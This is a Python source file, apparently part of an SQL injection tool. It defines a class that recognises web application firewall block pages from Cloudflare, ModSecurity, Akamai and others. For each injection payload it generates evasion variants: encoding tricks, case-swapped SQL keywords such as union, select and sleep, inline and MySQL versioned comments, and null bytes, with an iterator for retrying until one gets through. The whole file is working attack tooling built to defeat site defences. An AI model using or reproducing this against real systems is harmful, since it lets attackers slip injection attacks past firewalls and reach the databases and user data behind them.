from urllib.parse import quote

BLOCK_CODES = {403, 406, 419, 429, 503}
BLOCK_MARKERS = [
    "access denied", "blocked", "cloudflare", "mod_security", "modsecurity",
    "incapsula", "sucuri", "akamai", "request rejected", "not acceptable",
    "forbidden", "attack detected",
]

class WafEncoder:
    """Generates payload variants for WAF evasion."""
    def __init__(self):
        self._idx = 0

    def is_blocked(self, resp: dict) -> bool:
        if not resp:
            return False
        # Strong signal: HTTP status from WAF block list
        if resp["status"] in BLOCK_CODES:
            return True
        # Weak signal: only trigger if the response is SHORT (typical WAF block page)
        # and contains a block phrase. A full content page with the word "blocked"
        # somewhere is NOT a WAF block.
        if resp["length"] > 3000:
            return False
        low = resp["text"].lower()[:2000]
        return any(m in low for m in BLOCK_MARKERS)
    
    def variants(self, payload: str) -> list:
        out = [payload]
        # URL-encode the quote only
        out.append(payload.replace("'", "%27"))
        # Double URL-encode
        out.append(payload.replace("'", "%2527"))
        # URL-encode all
        out.append(quote(payload, safe=""))
        # Case-swap keywords
        out.append(self._swap_case(payload))
        # Inline comment every space
        out.append(payload.replace(" ", "/**/"))
        # Newline for space
        out.append(payload.replace(" ", "%0A"))
        # Tab for space
        out.append(payload.replace(" ", "%09"))
        # MySQL versioned comment
        out.append(payload.replace(" ", "/*!*/"))
        # Null byte append
        out.append(payload + "%00")
        # HTML entity for quote
        out.append(payload.replace("'", "&#39;"))
        # Unicode escape
        out.append(payload.replace("'", "\\u0027"))
        # Dedupe while preserving order
        seen, uniq = set(), []
        for v in out:
            if v not in seen:
                seen.add(v)
                uniq.append(v)
        return uniq

    def _swap_case(self, s: str) -> str:
        keywords = ["select", "union", "and", "or", "from", "where",
                    "sleep", "delay", "waitfor", "cast", "convert"]
        out = s
        for kw in keywords:
            i = 0
            while True:
                j = out.lower().find(kw, i)
                if j == -1:
                    break
                swapped = "".join(
                    c.upper() if k % 2 == 0 else c.lower()
                    for k, c in enumerate(out[j:j+len(kw)])
                )
                out = out[:j] + swapped + out[j+len(kw):]
                i = j + len(kw)
        return out

    def next_variant(self, payload: str):
        """Iterator for adaptive retry."""
        for v in self.variants(payload):
            yield v